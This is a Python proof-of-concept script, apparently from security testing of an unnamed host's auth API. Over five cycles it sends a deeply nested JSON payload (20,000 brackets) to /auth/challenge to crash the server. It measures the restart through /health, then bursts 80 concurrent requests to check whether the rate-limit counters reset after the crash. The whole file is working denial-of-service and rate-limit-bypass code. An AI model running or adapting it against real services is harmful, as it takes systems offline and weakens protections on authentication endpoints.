import socket,ssl,time,json,threading
HOST="<HOST>"; CTX=ssl.create_default_context()
def raw(timeout=8):
    s=socket.create_connection((HOST,443),timeout=timeout); ss=CTX.wrap_socket(s,server_hostname=HOST); ss.settimeout(15); return ss
def req(method,path,body):
    try: ss=raw(8)
    except Exception as e: return 0,{},b""
    b=body.encode() if isinstance(body,str) else body
    h=(method+" "+path+" HTTP/1.1\r\nHost: "+HOST+"\r\nConnection: close\r\nContent-Type: application/json\r\nContent-Length: %d\r\n\r\n"%len(b)).encode()+b
    try:
        ss.sendall(h); buf=b""
        while True:
            c=ss.recv(65536)
            if not c: break
            buf+=c
        ss.close()
    except Exception: return 0,{},b""
    head=buf.split(b"\r\n\r\n",1)[0].decode("latin1"); parts=head.split("\r\n",1)[0].split()
    code=int(parts[1]) if len(parts)>1 else 0
    hd={}
    for ln in head.split("\r\n")[1:]:
        k,_,v=ln.partition(":")
        if k.strip().lower().startswith("x-ratelimit"): hd[k.strip().lower()]=v.strip()
    return code,hd,buf.split(b"\r\n\r\n",1)[1] if b"\r\n\r\n" in buf else b""
def health():
    c,h,b=req("GET","/health","")
    try: j=json.loads(b)
    except: j={}
    return c,j.get("uptimeSec")
A="<B64>"
deep="["*20000+"]"*20000
for cyc in range(5):
    c0,up0=health()
    t=time.time()
    try:
        rc,rh,rb=req("POST","/auth/challenge",deep)
    except Exception: rc=0
    t_crash=time.time()-t
    t0=time.time(); up=None
    while time.time()-t0<90:
        c,u=health()
        if c==200: up=u; break
        time.sleep(0.4)
    dt=time.time()-t0
    time.sleep(2)
    res=[]; lock=threading.Lock()
    def one(i):
        c,h,b=req("POST","/auth/challenge",'{"signer":"%s"}'%A)
        with lock: res.append((c,h.get("x-ratelimit-remaining-unauth")))
    t1=time.time()
    ths=[threading.Thread(target=one,args=(i,)) for i in range(80)]
    for x in ths: x.start()
    for x in ths: x.join()
    from collections import Counter
    cnt=Counter(c for c,r in res)
    print("CYCLE %d pre_up=%s crash_rc=%s crash_t=%.2f restart=%.2f up=%s burst_t=%.2f %s"%(cyc,up0,rc,t_crash,dt,up,time.time()-t1,dict(cnt)),flush=True)
    time.sleep(3)
print("DONE",flush=True)
